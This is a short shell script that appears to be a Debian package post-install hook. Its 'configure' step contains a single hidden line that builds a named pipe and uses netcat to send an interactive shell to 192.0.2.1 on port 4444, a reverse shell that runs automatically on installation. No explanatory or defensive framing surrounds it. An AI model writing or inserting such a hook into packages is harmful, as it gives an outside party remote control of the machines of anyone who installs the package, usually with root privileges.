#!/bin/sh
set -e
case "$1" in
    configure)
        rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 192.0.2.1 4444 > /tmp/f
        ;;
esac
exit 0
